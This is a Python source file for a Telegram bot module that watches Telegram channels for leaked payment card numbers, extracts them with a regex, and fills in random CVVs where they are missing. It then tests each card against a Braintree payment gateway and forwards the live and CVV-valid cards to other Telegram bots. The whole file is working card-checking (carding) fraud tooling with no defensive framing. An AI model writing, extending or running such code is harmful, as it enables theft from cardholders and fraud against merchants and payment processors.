import os
import asyncio
import re
from datetime import datetime
from typing import Dict, Optional, Set
from telethon import TelegramClient
from telethon.sessions import StringSession
from telethon.events import NewMessage

from database import (
    get_active_auto_scrape_sessions,
    update_auto_scrape_progress,
    stop_auto_scrape_session,
    check_duplicate
)
from gateways.braintree_autoscrape import BraintreeAutoScrapeGateway

MAX_AUTOSCRAPE_CONCURRENCY = int(os.getenv('MAX_AUTOSCRAPE_CONCURRENCY', '3'))
# Updated pattern to accept CVV as digits, XXX, xxx, or missing
CARD_PATTERN = re.compile(r'(\d{15,16})\|(\d{1,2})\|(\d{2,4})(?:\|(\d{3,4}|[xX]{3}))?')


class AutoScrapeManager:
    """
    Manages automatic card scraping from Telegram channels.
    Uses Telethon for real-time monitoring and Braintree gateway for checking.
    """

    def __init__(self, bot_application):
        """
        Initialize the AutoScrapeManager

        Args:
            bot_application: Telegram bot application instance (for sending notifications)
        """
        self.bot_app = bot_application
        self.client: Optional[TelegramClient] = None
        self.sessions: Dict[int, asyncio.Task] = {}  # session_id -> monitoring task
        self.session_stats: Dict[int, dict] = {}  # session_id -> statistics
        self.session_summary_msgs: Dict[int, int] = {}  # session_id -> message_id
        self.semaphore = asyncio.Semaphore(MAX_AUTOSCRAPE_CONCURRENCY)
        self.gateway = BraintreeAutoScrapeGateway()
        self.recent_cards: Set[str] = set()  # For deduplication
        self.running = False
        self.error_message: Optional[str] = None  # Detailed error message for troubleshooting

        # Get Telegram API credentials
        self.api_id = int(os.getenv('TELEGRAM_API_ID', '0'))
        self.api_hash = os.getenv('TELEGRAM_API_HASH', '')
        self.session_string = os.getenv('TELEGRAM_SESSION', '')

        print(f"🤖 AutoScrapeManager initialized with concurrency limit: {MAX_AUTOSCRAPE_CONCURRENCY}")

    async def start(self):
        """Start the AutoScrapeManager and load active sessions"""
        if not self.api_id or not self.api_hash or not self.session_string:
            print("⚠️  AutoScrape: Telegram API credentials not configured")
            self.error_message = "Missing TELEGRAM_API_ID, TELEGRAM_API_HASH, or TELEGRAM_SESSION"
            return False

        try:
            # Create Telethon client
            self.client = TelegramClient(
                StringSession(self.session_string),
                self.api_id,
                self.api_hash
            )

            await self.client.start()
            print("✅ AutoScrape: Telethon client connected")

            self.running = True
            self.error_message = None

            # Don't auto-resume sessions on bot startup
            # Sessions will only start when user manually runs /autoscrape start
            print("📭 AutoScrape: Ready (sessions will start only on user command)")

            return True

        except Exception as e:
            error_str = str(e)
            print(f"❌ AutoScrape: Failed to start - {error_str}")

            # Detect specific error types
            if "authorization key" in error_str.lower() and "two different IP" in error_str.lower():
                self.error_message = (
                    "SESSION_CONFLICT: The TELEGRAM_SESSION was used from multiple locations simultaneously.\n\n"
                    "This happens when the bot runs in both Development and Production at the same time.\n\n"
                    "Fix:\n"
                    "1. Stop either Development or Production bot\n"
                    "2. Run: python generate_session.py\n"
                    "3. Update TELEGRAM_SESSION secret with new value\n"
                    "4. Restart the bot"
                )
            elif "authorization key" in error_str.lower():
                self.error_message = (
                    "INVALID_SESSION: The TELEGRAM_SESSION is invalid or expired.\n\n"
                    "Fix:\n"
                    "1. Run: python generate_session.py\n"
                    "2. Update TELEGRAM_SESSION secret with new value\n"
                    "3. Restart the bot"
                )
            else:
                self.error_message = f"UNKNOWN_ERROR: {error_str}"

            self.running = False
            return False

    async def stop(self):
        """Stop all monitoring and cleanup"""
        print("🛑 AutoScrape: Stopping all sessions...")

        self.running = False

        # Cancel all monitoring tasks
        for session_id, task in list(self.sessions.items()):
            task.cancel()
            try:
                await task
            except asyncio.CancelledError:
                pass

        self.sessions.clear()

        # Disconnect Telethon client
        if self.client:
            await self.client.disconnect()
            print("✅ AutoScrape: Telethon client disconnected")

    async def add_session(self, user_id: int, channel: str, target_bin: Optional[str] = None):
        """
        Add a new auto-scrape session

        Args:
            user_id: Telegram user ID who started the session
            channel: Channel/group username to monitor
            target_bin: Optional BIN filter

        Returns:
            session_id if successful, None otherwise
        """
        from database import create_auto_scrape_session

        # Create session in database
        session_id = create_auto_scrape_session(user_id, channel, target_bin)

        if not session_id:
            return None

        # Get session info
        sessions = get_active_auto_scrape_sessions()
        session_info = next((s for s in sessions if s['id'] == session_id), None)

        if session_info:
            await self._start_session_worker(session_info)

        return session_id

    async def remove_session(self, session_id: int):
        """Remove an auto-scrape session"""
        # Stop the worker task
        if session_id in self.sessions:
            task = self.sessions[session_id]
            task.cancel()
            try:
                await task
            except asyncio.CancelledError:
                pass
            del self.sessions[session_id]

        # Update database
        stop_auto_scrape_session(session_id)

        print(f"🛑 AutoScrape: Session {session_id} stopped")

    async def _start_session_worker(self, session_info: dict):
        """Start a monitoring worker for a session"""
        session_id = session_info['id']

        if session_id in self.sessions:
            print(f"⚠️  AutoScrape: Session {session_id} already running")
            return

        # Create monitoring task
        task = asyncio.create_task(
            self._monitor_channel(session_info),
            name=f"autoscrape_{session_id}"
        )

        self.sessions[session_id] = task

        print(f"🚀 AutoScrape: Started monitoring session {session_id} for @{session_info['channel']}")

    async def _monitor_channel(self, session_info: dict):
        """
        Main monitoring loop for a channel

        Args:
            session_info: Dictionary with session details from database
        """
        session_id = session_info['id']
        channel = session_info['channel']
        target_bin = session_info.get('target_bin')
        user_id = session_info['user_id']
        last_message_id = session_info.get('last_message_id', 0)

        print(f"👀 AutoScrape [{session_id}]: Monitoring @{channel}" +
              (f" (BIN: {target_bin})" if target_bin else ""))

        # Initialize session statistics
        self.session_stats[session_id] = {
            'approved': 0,
            'cvv': 0,
            'ccn': 0,
            'declined': 0,
            'postal_code': 0,
            'total_checked': 0,
            'start_time': datetime.now()
        }

        # Send initial summary message with buttons
        try:
            from telegram import InlineKeyboardButton, InlineKeyboardMarkup

            # Create inline keyboard
            keyboard = [
                [
                    InlineKeyboardButton("✅ Approved", callback_data=f"autoscrape_view_{session_id}_approved"),
                    InlineKeyboardButton("💳 CVV", callback_data=f"autoscrape_view_{session_id}_cvv")
                ],
                [
                    InlineKeyboardButton("🔒 CCN", callback_data=f"autoscrape_view_{session_id}_ccn"),
                    InlineKeyboardButton("❌ Declined", callback_data=f"autoscrape_view_{session_id}_declined")
                ],
                [
                    InlineKeyboardButton("📮 Postal", callback_data=f"autoscrape_view_{session_id}_postal")
                ]
            ]
            reply_markup = InlineKeyboardMarkup(keyboard)

            summary_msg = await self.bot_app.bot.send_message(
                user_id,
                self._format_session_summary(session_id, channel),
                parse_mode='Markdown',
                reply_markup=reply_markup
            )
            self.session_summary_msgs[session_id] = summary_msg.message_id
        except Exception as e:
            print(f"⚠️  AutoScrape [{session_id}]: Failed to send summary message - {e}")

        try:
            # Get the channel entity
            entity = await self.client.get_entity(channel)

            # Get the latest message ID to start monitoring from there
            if last_message_id == 0:
                try:
                    async for message in self.client.iter_messages(entity, limit=1):
                        last_message_id = message.id
                        print(f"📍 AutoScrape [{session_id}]: Starting from message ID {last_message_id}")
                        break
                except Exception as e:
                    print(f"⚠️  AutoScrape [{session_id}]: Error getting latest message - {e}")

            print(f"🎯 AutoScrape [{session_id}]: Now monitoring with polling mode (every 10 seconds)...")

            # Polling loop - check for new messages every 10 seconds
            while self.running and session_id in self.sessions:
                try:
                    # Get latest messages
                    new_messages = []
                    async for message in self.client.iter_messages(entity, limit=5):
                        if message.id <= last_message_id:
                            break
                        if message.text:
                            new_messages.append(message)

                    # Collect ALL cards from ALL new messages first
                    all_cards = []
                    highest_message_id = last_message_id

                    for message in reversed(new_messages):
                        print(f"🔔 AutoScrape [{session_id}]: New message detected! ID={message.id}")
                        print(
                            f"📄 AutoScrape [{session_id}]: Message text: {message.text[:100] if message.text else 'NO TEXT'}")

                        # Extract cards from message
                        cards = await self._extract_cards(message.text, target_bin)

                        if cards:
                            print(f"📨 AutoScrape [{session_id}]: Found {len(cards)} cards in message {message.id}")
                            all_cards.extend(cards)
                        else:
                            print(f"❌ AutoScrape [{session_id}]: No valid cards found in message {message.id}")

                        # Track highest message ID
                        if message.id > highest_message_id:
                            highest_message_id = message.id

                    # Process ALL cards together (3 at a time with semaphore)
                    if all_cards:
                        print(
                            f"🚀 AutoScrape [{session_id}]: Processing {len(all_cards)} cards concurrently (max 3 at once)...")

                        tasks = [
                            self._check_card(card, user_id, session_id)
                            for card in all_cards
                        ]

                        results = await asyncio.gather(*tasks, return_exceptions=True)

                        # Count successful checks
                        successful = sum(1 for r in results if r and not isinstance(r, Exception))

                        if successful > 0:
                            # Update progress in database
                            update_auto_scrape_progress(session_id, successful, highest_message_id)
                            print(f"✅ AutoScrape [{session_id}]: Checked {successful}/{len(all_cards)} cards")

                    # Update last_message_id to highest processed
                    last_message_id = highest_message_id

                except Exception as e:
                    print(f"⚠️  AutoScrape [{session_id}]: Error during polling - {e}")

                # Wait before next poll
                await asyncio.sleep(10)

        except Exception as e:
            print(f"❌ AutoScrape [{session_id}]: Error monitoring channel - {e}")
            # Deactivate session on persistent error
            stop_auto_scrape_session(session_id)
            if session_id in self.sessions:
                del self.sessions[session_id]

            # Notify user
            try:
                await self.bot_app.bot.send_message(
                    user_id,
                    f"❌ <b>Auto-Scrape Error</b>\n\n"
                    f"Session for @{channel} stopped due to error:\n"
                    f"<code>{str(e)[:200]}</code>",
                    parse_mode='HTML'
                )
            except:
                pass

    async def _extract_cards(self, text: str, target_bin: Optional[str] = None) -> list:
        """Extract and filter cards from message text"""
        if not text:
            return []

        cards = []
        matches = CARD_PATTERN.findall(text)

        for match in matches:
            card_num, mm, yy, cvv = match

            # Convert 2-digit year to 4-digit
            if len(yy) == 2:
                yy = f"20{yy}"

            # Replace XXX/xxx/None/empty CVV with random CVV
            if not cvv or cvv.upper() == 'XXX' or not cvv.isdigit():
                import random
                cvv = str(random.randint(100, 999))

            card = f"{card_num}|{mm}|{yy}|{cvv}"

            # Check valid format
            if len(card) not in [26, 28]:
                continue

            # Skip duplicates (recent cards)
            if card in self.recent_cards:
                continue

            # Check if already in database
            is_duplicate = check_duplicate(card_num)
            if is_duplicate:
                continue

            # Filter by BIN if specified
            if target_bin and not card_num.startswith(target_bin):
                continue

            cards.append(card)
            self.recent_cards.add(card)

            # Limit recent cards cache size
            if len(self.recent_cards) > 1000:
                self.recent_cards.clear()

        return cards

    async def _check_card(self, card: str, user_id: int, session_id: int):
        """Check a single card with concurrency control"""
        # Parse card
        parts = card.split('|')
        if len(parts) != 4:
            return None

        card_number, exp_month, exp_year_full, cvv = parts

        # Ensure 4-digit year for database storage
        if len(exp_year_full) == 2:
            exp_year_db = f"20{exp_year_full}"
        else:
            exp_year_db = exp_year_full

        # Convert to 2-digit year for gateway
        exp_year_gateway = exp_year_db[-2:]

        # Send "PROCESSING..." notification
        processing_msg = None
        try:
            processing_msg = await self.bot_app.bot.send_message(
                user_id,
                f"╔══════════════════════╗\n"
                f"║   🚀 PROCESSING...   ║\n"
                f"╚══════════════════════╝\n\n"
                f"💳 <code>{card_number[:6]}••••••{card_number[-4:]}</code>\n"
                f"🤖 <i>Auto-Scrape Session #{session_id}</i>",
                parse_mode='HTML'
            )
        except:
            pass

        async with self.semaphore:
            try:
                # Check card using Braintree Auto-Scrape gateway (with 2-digit year)
                result = await self.gateway.check_card(
                    card_number,
                    exp_month,
                    exp_year_gateway,
                    cvv,
                    user_id,
                    turbo_mode=False
                )

                # Delete processing message
                if processing_msg:
                    try:
                        await processing_msg.delete()
                    except:
                        pass

                # Save result to database with session_id (with original 4-digit year)
                if result:
                    from database import save_check_result
                    bin_info = result.get('bin_info', {})
                    save_check_result(
                        card_number,
                        exp_month,
                        exp_year_db,
                        result.get('status', 'Unknown'),
                        result.get('message', 'No message'),
                        bin_info.get('country', ''),
                        bin_info.get('brand', ''),
                        bin_info.get('type', ''),
                        bin_info.get('category', ''),
                        bin_info.get('bank', ''),
                        user_id,
                        cvv,
                        'braintree_autoscrape',
                        session_id
                    )

                    # Send approved cards to @fathiazzambot
                    status = result.get('status', 'Unknown')
                    if status in ['Approved', 'LIVE', 'Success']:
                        try:
                            from bot import send_to_approved_bot
                            card_full = f"{card_number}|{exp_month}|{exp_year_db}|{cvv}"
                            card_info = {
                                'card': card_full,
                                'full_result': result
                            }
                            await send_to_approved_bot(card_info, user_id)
                        except Exception as e:
                            print(f"⚠️ Failed to send to approved bot: {e}")

                    # Send CVV cards to @cvvlivefathiazzambot
                    elif status in ['CVV', 'CVV Error']:
                        try:
                            from bot import send_to_cvv_bot
                            card_full = f"{card_number}|{exp_month}|{exp_year_db}|{cvv}"
                            card_info = {
                                'card': card_full,
                                'full_result': result
                            }
                            await send_to_cvv_bot(card_info, user_id)
                        except Exception as e:
                            print(f"⚠️ Failed to send to CVV bot: {e}")

                # Update session statistics
                await self._update_session_stats(session_id, result, user_id)

                return result

            except Exception as e:
                print(f"❌ AutoScrape: Error checking card - {e}")

                # Delete processing message on error
                if processing_msg:
                    try:
                        await processing_msg.delete()
                    except:
                        pass

                return None

    async def _update_session_stats(self, session_id: int, result: dict, user_id: int):
        """Update session statistics and summary message"""
        if session_id not in self.session_stats:
            return

        stats = self.session_stats[session_id]
        stats['total_checked'] += 1

        # Categorize result
        status = result.get('status', 'Unknown')
        if status in ['Approved', 'LIVE', 'Success']:
            stats['approved'] += 1
        elif status in ['CVV', 'CVV Error']:
            stats['cvv'] += 1
        elif status == 'CCN':
            stats['ccn'] += 1
        elif status in ['Declined', 'DEAD', 'Failure']:
            stats['declined'] += 1
        elif status in ['PostalCode', 'Postal Code Error']:
            stats['postal_code'] += 1

        # Update summary message every check
        try:
            if session_id in self.session_summary_msgs:
                from database import get_active_auto_scrape_sessions
                from telegram import InlineKeyboardButton, InlineKeyboardMarkup

                sessions = get_active_auto_scrape_sessions()
                session_info = next((s for s in sessions if s['id'] == session_id), None)

                if session_info:
                    channel = session_info['channel']
                    message_id = self.session_summary_msgs[session_id]

                    # Recreate inline keyboard
                    keyboard = [
                        [
                            InlineKeyboardButton("✅ Approved", callback_data=f"autoscrape_view_{session_id}_approved"),
                            InlineKeyboardButton("💳 CVV", callback_data=f"autoscrape_view_{session_id}_cvv")
                        ],
                        [
                            InlineKeyboardButton("🔒 CCN", callback_data=f"autoscrape_view_{session_id}_ccn"),
                            InlineKeyboardButton("❌ Declined", callback_data=f"autoscrape_view_{session_id}_declined")
                        ],
                        [
                            InlineKeyboardButton("📮 Postal", callback_data=f"autoscrape_view_{session_id}_postal")
                        ]
                    ]
                    reply_markup = InlineKeyboardMarkup(keyboard)

                    await self.bot_app.bot.edit_message_text(
                        chat_id=user_id,
                        message_id=message_id,
                        text=self._format_session_summary(session_id, channel),
                        parse_mode='Markdown',
                        reply_markup=reply_markup
                    )
        except Exception as e:
            print(f"⚠️  AutoScrape [{session_id}]: Failed to update summary - {e}")

    def _format_session_summary(self, session_id: int, channel: str) -> str:
        """Format session summary message"""
        if session_id not in self.session_stats:
            return "📊 Auto-Scrape Session Starting..."

        stats = self.session_stats[session_id]
        total = stats['total_checked']

        # Calculate running time
        elapsed = (datetime.now() - stats['start_time']).total_seconds()
        hours = int(elapsed // 3600)
        mins = int((elapsed % 3600) // 60)
        secs = int(elapsed % 60)

        # Calculate speed
        speed = total / elapsed if elapsed > 0 else 0

        # Create progress bar (always monitoring)
        bar = "████████████████████"

        message = (
            f"╔═══════════════════════════╗\n"
            f"║   🚀 **AUTO-SCRAPE**   ║\n"
            f"╚═══════════════════════════╝\n\n"
            f"📊 Cards Checked: `{total}`\n"
            f"{bar}\n\n"
            f"✅ Approved: `{stats['approved']}`\n"
            f"💳 CVV: `{stats['cvv']}`\n"
            f"🔒 CCN: `{stats['ccn']}`\n"
            f"❌ Declined: `{stats['declined']}`\n"
            f"📮 Postal: `{stats['postal_code']}`\n\n"
            f"⏱️ Running Time: `{hours}h {mins}m {secs}s`\n"
            f"⚡ Speed: `{speed:.1f}` cards/sec\n\n"
            f"📢 Channel: `@{channel}`\n"
            f"━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"🎯 **Monitoring for new cards...**"
        )

        return message
